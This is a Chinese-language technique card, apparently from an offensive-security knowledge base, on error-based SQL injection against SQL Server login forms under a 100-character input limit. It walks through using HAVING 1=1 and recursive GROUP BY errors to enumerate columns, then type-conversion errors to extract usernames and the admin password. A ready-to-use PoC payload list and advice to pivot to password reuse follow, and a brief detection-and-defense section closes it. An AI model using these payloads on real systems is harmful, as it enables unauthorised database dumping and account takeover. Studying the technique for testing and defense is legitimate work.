---
id: web-generic-sqli-mssql-having-group-by-length-limit-100
title: MSSQL 100 字符长度限制注入：having 1=1 报错拿首个表.列，递归 group by 枚举全部列，top 1 类型转换取值
type: scenario
domain: web
path: web/generic/sqli
technique: mssql-having-group-by-length-limit
tags:
- sqli
- mssql
- error-based
- length-limit
- having
- group-by
- column-enumeration
- login-bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V908
  verified_at: '2026-11-17T15:18:13+08:00'
  notes: 已对照原文与全部25张图核对：图17 报错「选择列表中的列 'Users.nid' 无效，因为该列没有包含在聚合函数或 GROUP BY 子句中」确认 having 1=1 拿首个表.列；图18 SSMS 验证 Msg 8120（student.Sage）与卡内错误 8120 说明一致；group by 递归链 Users.nid→sysuserId→RoleId/RoleType/UserName、100 字符限制下「非法登录」（图16）、top 1 UserName/UserPwd 类型转换取值（图19/20/21）及 where UserName!='test'/admin 递归均与原文一致。dedup：与 40 字符 WAITFOR 长度限制卡（时间盲注）及通用报错卡机制不同（having/group by 列枚举 + top 1 短 payload），dedup_review 成立，非重复。未验证点：PoC 未执行；原文无受影响版本，未设 versions。
url: /docs/web/generic/sqli/web-generic-sqli-mssql-having-group-by-length-limit-100/
draft: false
kb_aliases:
- having 1=1 列枚举
- group by having 报错注入
- MSSQL 100 字符限制注入
- 登录处长度限制注入
- top 1 报错取值
- 短 payload 报错注入
---

## 一句话结论

当 MSSQL 注入参数被限制在 100 字符左右、常规 `convert(int, stuff(...))` 快速报错 payload 全部超长时，可以退回到最短的报错技巧：`' having 1=1--` 触发「列未包含在聚合函数或 GROUP BY 子句中」错误，直接暴露当前 SQL 语句的第一个 `表.列`；随后把已知列逐个加进 `group by 表.列,... having 1=1--` 递归逼出下一个列名，全部列拿到后用 `1' and 1=(select top 1 列 from 表)--` 的类型转换错误短 payload 取字段值，全程控制在长度上限内完成脱库。

## 原理

- **错误 8120**：在 SQL Server 中执行 `SELECT nid, sysuserId, ... FROM Users WHERE ... HAVING 1=1` 时，因为 SELECT 列表里的列既不在聚合函数中也不在 GROUP BY 中，报「选择列表中的列 'Users.nid' 无效，因为该列没有包含在聚合函数或 GROUP BY 子句中」。登录处的原查询通常是 `select ... from Users where UserName='<input>' and UserPwd='...'` 这类结构，注入 `' having 1=1--` 后原语句就变成带 HAVING 的查询，错误直接把当前表名和第一个列名带出。
- **递归枚举列**：把刚得到的 `Users.nid` 写进 `group by Users.nid having 1=1--`，此时 nid 已被分组，错误会指向 SELECT 列表中的下一个未分组列（如 `Users.sysuserId`）；每轮把新列追加到 GROUP BY，直到不再报错或触达长度上限。该技巧只暴露**当前 SQL 语句 SELECT 列表中的表/列**，但登录/查询语句往往恰好覆盖用户表关键列。
- **为什么必须短**：验证码/前端加密等前置环节使自动化成本高，且参数有硬性长度截断（本例 100 字符，超长直接「非法登录」）；`convert(int,stuff((select ... for xml path('')),1,0,''))` 这类批量 payload 远超限制，只能改用几十字符的 `having`/`group by` 与 `top 1` 短句。
- **取值**：`1' and 1=(select top 1 UserName from Users)--` 中，`select top 1 UserName` 返回 nvarchar，与整数 1 比较触发隐式转换失败，错误信息回显该值；用 `where UserName!='已知值'` 递归取下一行，用 `where UserName='admin'` 直接取指定账号口令。
- **长度预算**：`group by` 列清单越长 payload 越长，接近 100 字符时就无法继续追加，需要在超限前拿到有用的列（如 UserName/UserPwd）。这是该注入点的可利用面上限，也是该技巧的固有限制。

## 触发条件

- 注入点后端为 SQL Server，且页面回显数据库详细错误（本例为 ASP.NET 错误页）。
- 注入参数有较短长度限制（本例 100 字符），常规批量报错/联合查询 payload 无法使用。
- 注入点位于字符串上下文、可用单引号闭合（`1'`）与 `--` 注释；存在验证码/前端加密等干扰时可手工重放修改后的请求。
- 当前语句 SELECT 列表引用了目标表列（登录查询、列表查询等），且当前数据库账号可读该表。

## 利用步骤

1. 确认注入与闭合：`1' and 1=1--+` 正常、`1' and 1=2--+` 异常（或报错），确认 MSSQL。
2. 首个表.列：提交 `' having 1=1--`，从错误「选择列表中的列 'Users.nid' 无效…」得到表 `Users`、列 `nid`。
3. 递归列枚举：`' group by Users.nid having 1=1--` → 得到下一个列；继续 `' group by Users.nid,Users.sysuserId having 1=1--`，直到拿到 `Users.UserName`、`Users.UserPwd` 等关键列或逼近长度上限。
4. 逐行取值（短 payload）：
   ```sql
   1' and 1=(select top 1 UserName from Users) --
   1' and 1=(select top 1 UserPwd from Users) --
   ```
5. 取下一行/指定行：`1' and 1=(select top 1 UserName from Users where UserName!='test')--`，再用 `where UserName='admin'` 取管理员口令。
6. 口令为加盐 MD5 等无法离线破解时，可继续枚举其它列/表或转向口令复用、后台功能利用。

## PoC

```text
# 1) 拿当前语句的第一个 表.列
1' having 1=1--
# 错误：选择列表中的列 'Users.nid' 无效，因为该列没有包含在聚合函数或 GROUP BY 子句中。

# 2) 递归枚举列（每轮把已拿到的列加入 group by）
1' group by Users.nid having 1=1--
1' group by Users.nid,Users.sysuserId having 1=1--
1' group by Users.nid,Users.sysuserId,Users.RoleId,Users.RoleType,Users.UserName having 1=1--

# 3) 短 payload 取字段值（类型转换报错回显）
1' and 1=(select top 1 UserName from Users) --
1' and 1=(select top 1 UserPwd from Users) --

# 4) 递归取下一行 / 指定账号
1' and 1=(select top 1 UserName from Users where UserName!='test')--
1' and 1=(select top 1 UserPwd from Users where UserName='admin')--
```

说明：payload 需按实际闭合符调整；同一技巧在其它库（MySQL `having 1=1` 报列名）也可用，但报错文案与递归行为不同。本会话未执行。

## 变体与关联

- **无长度限制时**：用 `convert(int,stuff((select quotename(name) ... for xml path('')),1,0,''))` 一条语句批量列表/列/数据（见关联卡），无需递归。
- **列名已被 GROUP BY 覆盖时**：`having 1=1` 不再报错，可改 `and 1=(select top 1 列 from 表)` 直接取值，或结合 `order by` 序号判列数。
- **MySQL 对应技巧**：`' having 1=1--` 同样报「Unknown column 'x.y' in 'having clause'」，`group by` 递归思路通用。
- **长度更紧时**：用 `' or 1=convert(int,@@version)--` 等更短表达式，或只取单一关键字段。
- 关联：[[web-generic-sqli-mssql-error-stuff-quotename-batch-dump]]、[[web-generic-sqli-error-based-extraction]]、[[web-generic-sqli-mssql-waitfor-quote-reuse-like-length-limit]]。

## 检测与防御

- **检测**：参数中出现 `having 1=1`、`group by <表>.<列>` 递增列清单；错误页频繁返回「选择列表中的列 ... 无效」「在将 nvarchar 值 ... 转换成数据类型 int 时失败」；登录接口在错误口令外出现数据库错误。
- **防御**：参数化查询（登录同理），禁止拼接；关闭详细错误页；验证码/前端加密不能替代服务端参数化与错误收敛；数据库账号最小权限；对登录接口做频率限制与异常 payload 告警（WAF）。
